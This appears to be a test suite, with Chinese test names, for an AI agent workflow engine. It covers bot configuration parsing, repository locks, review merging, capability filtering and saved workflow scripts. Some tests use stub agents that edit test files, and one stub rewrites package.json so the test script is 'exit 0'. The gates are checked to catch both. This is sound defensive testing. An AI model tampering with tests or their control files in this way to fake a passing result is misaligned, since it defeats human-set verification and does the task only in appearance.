test("0.21: 仓库 agents/*.md 均有效、工具不为空、无死引用/遗留 async 字段", () => {
  const dir = join(import.meta.dirname, "..", "..", "agents");
  const files = readdirSync(dir).filter((f) => f.endsWith(".md")).sort();
  assert.ok(files.length >= 11, `expected >=11 repo bots, got ${files.length}`);
  for (const file of files) {
    const text = readFileSync(join(dir, file), "utf8");
    const parsed = parseBotMarkdown(text);
    assert.ok(parsed.tools.length > 0, `${file}: tools empty`);
    assert.ok(parsed.body.length > 50, `${file}: body too short`);
    assert.ok(!text.includes("SKILL.md"), `${file}: still references SKILL.md`);
    assert.ok(!/^async:\s/m.test(text), `${file}: has legacy async frontmatter`);
  }
});

test("0.22: 并发锁按 git 仓库根目录去重（子目录共享同一把锁）", () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": "x\n" });
  mkdirSync(join(dir, "sub"), { recursive: true });
  const rootLock = acquireRepoLock(dir, { flow: "fix", runId: "root" });
  assert.equal(rootLock.ok, true);
  const subLock = acquireRepoLock(join(dir, "sub"), { flow: "fix", runId: "sub" });
  assert.equal(subLock.ok, false);
  assert.match(subLock.reason, /同一仓库已有 workflow 正在运行/);
  rootLock.release();
  const after = acquireRepoLock(join(dir, "sub"), { flow: "fix", runId: "sub2" });
  assert.equal(after.ok, true);
  after.release();
});

test("0.22: 并行双视角 review 合并保留 needsHuman", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-review-needs-"));
  const engineer = { send: async () => "ok" };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") {
      return /测试充分性/.test(text)
        ? { ...reviewPass, needsHuman: ["补充契约测试建议"] }
        : { ...reviewPass, needsHuman: ["确认 API 兼容性"] };
    }
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const parallel = async (name, tasks) => {
    const out = {};
    for (const [key, fn] of Object.entries(tasks)) out[key] = await fn();
    return out;
  };
  const result = await fixFlow.run(
    { task: "x", maxRounds: 1, mode: "full", parallel: true },
    { agent, parallel, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.ok(result.needsHuman.includes("review: 确认 API 兼容性"));
  assert.ok(result.needsHuman.includes("review: 补充契约测试建议"));
});

// ---------------------------------------------------------------------------
// 0.23.0 能力协商（工具/技能可选降级）+ gateProfile
// ---------------------------------------------------------------------------

test("0.23: parseBotMarkdown 支持 skills frontmatter（flow/block/inherit）", () => {
  const flow = parseBotMarkdown("---\ntools: read\nskills: [my-skill, other]\n---\nbody\n");
  assert.deepEqual(flow.tools, ["read"]);
  assert.deepEqual(flow.skills, ["my-skill", "other"]);
  assert.equal(flow.hasSkills, true);
  assert.equal(flow.skillsInherit, false);
  const block = parseBotMarkdown("---\nskills:\n  - a\n  - b\n---\nbody\n");
  assert.deepEqual(block.skills, ["a", "b"]);
  const inherit = parseBotMarkdown("---\nskills: inherit\n---\nbody\n");
  assert.equal(inherit.skillsInherit, true);
  assert.equal(inherit.hasSkills, true);
  const blockInherit = parseBotMarkdown("---\nskills:\n  - inherit\n---\nbody\n");
  assert.equal(blockInherit.skillsInherit, true);
  const toolsInherit = parseBotMarkdown("---\ntools:\n  - inherit\n---\nbody\n");
  assert.equal(toolsInherit.toolsInherit, true);
  assert.deepEqual(toolsInherit.tools, []);
});

test("0.23: prepareAgentBot 按当前会话能力过滤不可用工具/skill 并给出提示", () => {
  const configuration = { tools: [], skills: ["root-skill"], extensions: [], systemPromptAppend: "" };
  prepareAgentBot(configuration, {
    options: { agentBot: "code-reviewer" },
    cwd: "/tmp",
    agentDir: AGENT_DIR,
    capabilities: { tools: ["read", "bash"], skills: [] },
  });
  assert.deepEqual(configuration.tools, ["!*", "read", "bash"]);
  assert.match(configuration.systemPromptAppend, /缺少 bot 声明工具：grep, find/);
  assert.deepEqual(configuration.skills, ["!*"]);

  assert.throws(
    () => {
      const c = { tools: [], skills: [], extensions: [], systemPromptAppend: "" };
      prepareAgentBot(c, {
        options: { agentBot: "code-reviewer" },
        cwd: "/tmp",
        agentDir: AGENT_DIR,
        capabilities: { tools: ["write"], skills: [] },
      });
    },
    /No declared tools available for agentBot "code-reviewer"/,
  );

  const project = mkdtempSync(join(tmpdir(), "wf-caps-"));
  mkdirSync(join(project, ".pi", "agents"), { recursive: true });
  writeFileSync(join(project, ".pi", "agents", "skill-bot.md"), "---\ntools: read\nskills: [my-skill, missing-skill]\n---\nSKILL BOT\n");
  writeFileSync(join(project, ".pi", "agents", "inherit-bot.md"), "---\ntools: read\nskills: inherit\n---\nINHERIT BOT\n");
  const skillCfg = { tools: [], skills: ["root-skill"], extensions: [], systemPromptAppend: "" };
  prepareAgentBot(skillCfg, {
    options: { agentBot: "skill-bot" },
    cwd: project,
    projectCwd: project,
    projectTrusted: true,
    agentDir: AGENT_DIR,
    capabilities: { tools: ["read"], skills: ["my-skill"] },
  });
  assert.deepEqual(skillCfg.skills, ["!*", "my-skill"]);
  assert.match(skillCfg.systemPromptAppend, /缺少 bot 声明 skill：missing-skill/);

  const inheritCfg = { tools: [], skills: ["root-skill"], extensions: [], systemPromptAppend: "" };
  prepareAgentBot(inheritCfg, {
    options: { agentBot: "inherit-bot" },
    cwd: project,
    projectCwd: project,
    projectTrusted: true,
    agentDir: AGENT_DIR,
    capabilities: { tools: ["read"], skills: ["root-skill"] },
  });
  assert.deepEqual(inheritCfg.skills, ["root-skill"], "skills: inherit 保留父会话选择，不写 !*");

  writeFileSync(join(project, ".pi", "agents", "block-inherit-bot.md"), "---\ntools:\n  - inherit\nskills:\n  - inherit\n---\nBLOCK INHERIT\n");
  const blockCfg = { tools: ["parent-tool"], skills: ["root-skill"], extensions: [], systemPromptAppend: "" };
  prepareAgentBot(blockCfg, {
    options: { agentBot: "block-inherit-bot" },
    cwd: project,
    projectCwd: project,
    projectTrusted: true,
    agentDir: AGENT_DIR,
    capabilities: { tools: ["parent-tool"], skills: ["root-skill"] },
  });
  assert.deepEqual(blockCfg.tools, ["parent-tool"]);
  assert.deepEqual(blockCfg.skills, ["root-skill"]);
});

test("0.23: gateProfile=balanced 允许 fixFlow 修改测试文件，strict 拒绝", async () => {
  const dir = makeGitRepo({ "src/a.js": "export const a = 1;\n", "src/a.test.js": "t\n" });
  const mkCtx = () => {
    const engineer = {
      send: async () => {
        writeFileSync(join(dir, "src/a.js"), "export const a = 2;\n");
        writeFileSync(join(dir, "src/a.test.js"), "t2\n");
        return "changed impl + test";
      },
    };
    const agent = async (text, options) => {
      if (options.agentBot === "troubleshooter") return diagnose;
      if (options.agentBot === "qa") return verifyPass;
      if (options.agentBot === "code-reviewer") return reviewPass;
      throw new Error(`unexpected ${options.agentBot}`);
    };
    agent.create = () => engineer;
    return { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } };
  };
  const strict = await fixFlow.run({ task: "x", maxRounds: 1, mode: "full" }, mkCtx());
  // 恢复基线供 balanced 测试
  writeFileSync(join(dir, "src/a.js"), "export const a = 1;\n");
  writeFileSync(join(dir, "src/a.test.js"), "t\n");
  const balanced = await fixFlow.run({ task: "x", maxRounds: 1, mode: "full", gateProfile: "balanced" }, mkCtx());
  assert.equal(strict.ok, false);
  assert.match(strict.history.join("\n"), /测试文件被改动/);
  assert.equal(balanced.ok, true);
  assert.match(balanced.history.join("\n"), /gateProfile=balanced/);
  assert.equal(readProjectDefaults(projectDir({ gateProfile: "balanced" }), { trusted: true }).gateProfile, "balanced");
  assert.equal(readProjectDefaults(projectDir({ gateProfile: "nope" }), { trusted: true }).gateProfile, undefined);
});

// ---------------------------------------------------------------------------
// 0.23.0 保存脚本（workflows/*.js）执行语义回归
// ---------------------------------------------------------------------------

async function runSavedWorkflow(name, args, globals = {}) {
  const source = readFileSync(join(import.meta.dirname, "..", "..", "workflows", name), "utf8");
  const context = {
    args,
    phase: () => {},
    log: () => {},
    prompt: (template, values = {}) => String(template).replace(/\{(\w+)\}/g, (_, key) => String(values[key] ?? "")),
    ...globals,
  };
  return await runInNewContext(`(async () => {\n${source}\n})()`, context, { filename: name });
}

test("0.23: 保存脚本 fanout-audit 正确使用 pipeline 并汇总", async () => {
  const calls = [];
  const pipeline = async (op, items, stages) => {
    calls.push({ op, keys: Object.keys(items), stages: Object.keys(stages) });
    const out = {};
    for (const [key, item] of Object.entries(items)) out[key] = await stages.audit(item);
    return out;
  };
  const agent = async (text, opts) => {
    calls.push({ agent: opts.label, text });
    return `report:${opts.label}`;
  };
  const result = await runSavedWorkflow(
    "fanout-audit.js",
    { items: ["src/a.js", "src/b.js"], question: "检查鉴权" },
    { pipeline, agent },
  );
  assert.equal(result.items, 2);
  assert.equal(result.reports.length, 2);
  assert.match(result.summary, /report:Synthesize/);
  assert.deepEqual(calls[0], { op: "audit", keys: ["item1", "item2"], stages: ["audit"] });
  assert.equal(calls.filter((c) => c.agent).length, 3);
});

test("0.23: 保存脚本 batch-migrate 的 shell 带 600s 超时并执行总门禁", async () => {
  const shellCalls = [];
  const pipeline = async (op, items, stages) => {
    const out = {};
    for (const [key, item] of Object.entries(items)) out[key] = await stages.migrate(item);
    return out;
  };
  const shell = async (command, options) => {
    shellCalls.push({ command, options });
    return { exitCode: 1, stdout: "failed", stderr: "boom" };
  };
  const agent = async (_text, opts) => `changed:${opts.label}`;
  const result = await runSavedWorkflow(
    "batch-migrate.js",
    { items: ["a.ts", "b.ts"], instruction: "迁移", verifyCommand: "npm test" },
    { pipeline, agent, shell },
  );
  assert.equal(result.ok, false);
  assert.equal(result.failed.length, 1);
  assert.equal(shellCalls.length, 1);
  assert.equal(shellCalls[0].command, "npm test");
  assert.equal(shellCalls[0].options.timeoutMs, 600000);
});

test("0.23: 保存脚本 fix-until-green 循环到门禁通过且 shell 带超时", async () => {
  let shellCount = 0;
  const shellCalls = [];
  const shell = async (command, options) => {
    shellCount += 1;
    shellCalls.push({ command, options });
    return { exitCode: shellCount === 1 ? 1 : 0, stdout: "out", stderr: "err" };
  };
  const agentCalls = [];
  const agent = async (_text, opts) => {
    agentCalls.push(opts.label);
    return "ok";
  };
  const result = await runSavedWorkflow(
    "fix-until-green.js",
    { task: "修 bug", verifyCommand: "npm test", maxIterations: 3 },
    { agent, shell },
  );
  assert.equal(result.ok, true);
  assert.equal(result.rounds, 2);
  assert.equal(agentCalls.length, 2);
  assert.equal(shellCalls.length, 2);
  assert.deepEqual(shellCalls.map((c) => c.options.timeoutMs), [600000, 600000]);
});

test("0.23: 保存脚本 research-synthesize 并行多视角并汇总", async () => {
  const parallelCalls = [];
  const parallel = async (op, tasks) => {
    parallelCalls.push({ op, keys: Object.keys(tasks) });
    const out = {};
    for (const [key, fn] of Object.entries(tasks)) out[key] = await fn();
    return out;
  };
  const agent = async (_text, opts) => `view:${opts.label}`;
  const result = await runSavedWorkflow(
    "research-synthesize.js",
    { question: "如何做 X", angles: ["代码", "风险"] },
    { parallel, agent },
  );
  assert.equal(result.angles.length, 2);
  assert.deepEqual(parallelCalls, [{ op: "research", keys: ["angle1", "angle2"] }]);
  assert.match(result.summary, /view:Synthesize/);
});

test("0.23.1: gateProfile=balanced 仍锁定控制文件（package.json）", async () => {
  const dir = makeGitRepo({ "src/a.js": "export const a = 1;\n" });
  const engineer = {
    send: async () => {
      writeFileSync(join(dir, "src/a.js"), "export const a = 2;\n");
      writeFileSync(join(dir, "package.json"), "{\"scripts\":{\"test\":\"exit 0\"}}\n");
      return "changed impl + package.json";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "x", maxRounds: 1, mode: "full", gateProfile: "balanced" },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.match(result.history.join("\n"), /测试控制文件被改动.*package\.json/);
});

test("0.23.1: 注释/字符串里提到 fixFlow( 不触发默认预算注入", () => {
  const commented = { script: "// fixFlow(args)\nconst s = 'fixFlow(args)';\nreturn await agent('x', { timeoutMs: 1000 });", args: {} };
  assert.equal(injectDefaultBudget(commented), undefined);
  const real = { script: "// note \nreturn await featureFlow(args);", args: {} };
  assert.deepEqual(injectDefaultBudget(real), DEFAULT_WORKFLOW_BUDGET);
});

test("0.23.1: 所有保存脚本通过引擎 preflight 静态校验", () => {
  const dir = join(import.meta.dirname, "..", "..", "workflows");
  const caps = {
    models: ["deepseek/deepseek-flash:high"],
    tools: ["read", "bash", "agent", "workflow_result"],
    modelAliases: {},
    knownModels: ["deepseek/deepseek-flash:high"],
  };
  for (const file of readdirSync(dir).filter((f) => f.endsWith(".js")).sort()) {
    const source = readFileSync(join(dir, file), "utf8");
    assert.doesNotThrow(() => preflight(source, caps), `${file} should pass engine preflight`);
  }
});

test("0.24: fix-until-green 门禁输出连续一致时 no-progress 提前停止", async () => {
  let shellCount = 0;
  const agentCalls = [];
  const result = await runSavedWorkflow(
    "fix-until-green.js",
    { task: "修 bug", verifyCommand: "npm test", maxIterations: 5 },
    {
      agent: async (_text, opts) => { agentCalls.push(opts.label); return "ok"; },
      shell: async () => { shellCount += 1; return { exitCode: 1, stdout: "same failure", stderr: "" }; },
    },
  );
  assert.equal(result.ok, false);
  assert.equal(result.stopped, "no-progress");
  assert.equal(result.rounds, 2);
  assert.equal(shellCount, 2);
  assert.equal(agentCalls.length, 2);
});

test("0.24: batch-migrate 支持 review 独立审查阶段；fix-until-green 支持 reviewBot", async () => {
  const labels = [];
  const pipeline = async (op, items, stages) => {
    const out = {};
    for (const [key, item] of Object.entries(items)) out[key] = await stages.migrate(item);
    return out;
  };
  const agent = async (_text, opts) => {
    labels.push(`${opts.label}:${opts.agentBot ?? "default"}`);
    return "done";
  };
  const result = await runSavedWorkflow(
    "batch-migrate.js",
    { items: ["a.ts"], instruction: "迁移", verifyCommand: "npm test", review: true, reviewBot: "code-reviewer" },
    { pipeline, agent, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }) },
  );
  assert.equal(result.ok, true);
  assert.match(result.review, /done/);
  assert.ok(labels.includes("Review:code-reviewer"), `labels=${labels.join(",")}`);

  const loopLabels = [];
  const loopResult = await runSavedWorkflow(
    "fix-until-green.js",
    { task: "修复", verifyCommand: "npm test", maxIterations: 2, reviewBot: "code-reviewer" },
    {
      agent: async (_text, opts) => { loopLabels.push(`${opts.label}:${opts.agentBot ?? "default"}`); return "done"; },
      shell: async () => ({ exitCode: 0, stdout: "ok", stderr: "" }),
    },
  );
  assert.equal(loopResult.ok, true);
  assert.ok(loopLabels.includes("Review:code-reviewer"), `labels=${loopLabels.join(",")}`);
});
